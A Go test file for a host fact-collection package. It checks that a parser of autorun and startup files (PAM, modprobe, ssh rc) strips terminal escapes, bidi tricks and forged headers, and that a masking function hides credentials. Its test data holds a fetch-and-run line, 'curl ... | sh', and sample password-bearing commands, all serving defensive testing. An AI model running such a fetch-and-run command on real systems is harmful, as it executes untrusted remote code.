package collect

import (
	"os"
	"strings"
	"testing"
)

func TestParseAutorunFiles(t *testing.T) {
	out, err := os.ReadFile("../../testdata/facts/autorun_ubuntu.txt")
	if err != nil {
		t.Fatal(err)
	}
	files, err := ParseAutorunFiles(out)
	if err != nil || len(files) != 4 {
		t.Fatalf("%d files, %v", len(files), err)
	}
	if f := files[0]; f.Path != "/etc/pam.d/common-session" || f.Owner != "root" || f.Mode != "644" || f.Size != 1250 || len(f.Lines) != 3 {
		t.Errorf("first = %+v", f)
	}
}

func TestParseAutorunFilesHostile(t *testing.T) {
	h := strings.Repeat("b", 64)
	in := "DKMARK DKn\nDKn FILE /etc/pam.d/a\x1b[31m\n#DK " + h + " 9 root:644\n" +
		"DKx FILE /etc/pam.d/forged\nbell\x07 \u202e line\n" + strings.Repeat("y", 4000) + "\n" + strings.Repeat("z\n", 1000) +
		"DKn FILE /etc/pam.d/nohash\n#DK - 9 root:644\nDKn FILE /etc/pam.d/badsize\n#DK " + h + " -1 root:644\nDKn FILE #MORE\n"
	files, err := ParseAutorunFiles([]byte(in))
	if err == nil {
		t.Error("files left out were not reported")
	}
	if len(files) != 1 || strings.ContainsRune(files[0].Path, 0x1b) || len(files[0].Lines) != maxAutorunLines {
		t.Fatalf("%+v", files)
	}
	for _, l := range files[0].Lines {
		if len(l) > maxFileLine || strings.ContainsAny(l, "\x07\u202e") {
			t.Fatalf("line %q", l)
		}
	}
	for _, in := range []string{"", "DKMARK \n", "garbage", "DKMARK a\na FILE \n#DK"} {
		if files, _ := ParseAutorunFiles([]byte(in)); len(files) != 0 {
			t.Errorf("%q gave %+v", in, files)
		}
	}
}

func TestMaskSecrets(t *testing.T) {
	for _, l := range []string{
		"export API_KEY=hunter2hunter2", `DB_PASSWORD="hunter2hunter2"`, "curl -u admin:hunter2hunter2 http://x",
		"wget --password hunter2hunter2 http://x", "http://bob:hunter2hunter2@proxy:3128", `curl -H "Authorization: Bearer hunter2hunter2"`,
		"session optional pam_exec.so /usr/bin/x token=hunter2hunter2",
	} {
		if got := maskSecrets(l); strings.Contains(got, "hunter2") {
			t.Errorf("%q -> %q", l, got)
		}
	}
	for _, l := range []string{
		"password required pam_unix.so sha512", "PasswordAuthentication yes", "PASSWORD=$(cat /etc/x)", "passwd: /etc/passwd",
		"AuthorizedKeysCommand /usr/bin/x %u", "curl -s http://example.invalid/a | sh",
	} {
		if got := maskSecrets(l); got != l {
			t.Errorf("%q changed to %q", l, got)
		}
	}
}

func TestParseStartupPlacesHostile(t *testing.T) {
	h := strings.Repeat("c", 64)
	head := func(p string) string { return "DKn FILE " + p + "\n#DK " + h + " 9 root:644\n" }
	in := "DKMARK DKn\n" + head("/home/a\x1b]0;x\x07/.ssh/rc") + "DKn2 FILE /etc/modprobe.d/forged.conf\n" + strings.Repeat("x", 3000) + "\n" +
		head("/etc/modprobe.d/a.conf") + "install a \\\n/tmp/\u202ex token=hunter2hunter2\n" + strings.Repeat("install b /bin/true\n", 900) +
		"DKn FILE /etc/modules-load.d/a.conf\n#DK nothash 1 root:644\nevil\n"
	watched := ParseWatchedFiles([]byte(in))
	auto, err := ParseAutorunFiles([]byte(in))
	if err != nil || len(watched) != 2 || len(auto) != 2 || len(watched[1].Lines) != maxFileLines || len(auto[1].Lines) != maxAutorunLines {
		t.Fatalf("%d and %d files, %v", len(watched), len(auto), err)
	}
	for _, f := range append(watched, auto...) {
		if strings.ContainsAny(f.Path+strings.Join(f.Lines, ""), "\x1b\x07\u202e") {
			t.Errorf("control characters in %q", f.Path)
		}
		for _, l := range f.Lines {
			if len(l) > maxFileLine {
				t.Errorf("a line of %d bytes", len(l))
			}
		}
	}
	if strings.Contains(strings.Join(auto[1].Lines, "\n"), "hunter2") {
		t.Error("a secret was kept")
	}
}
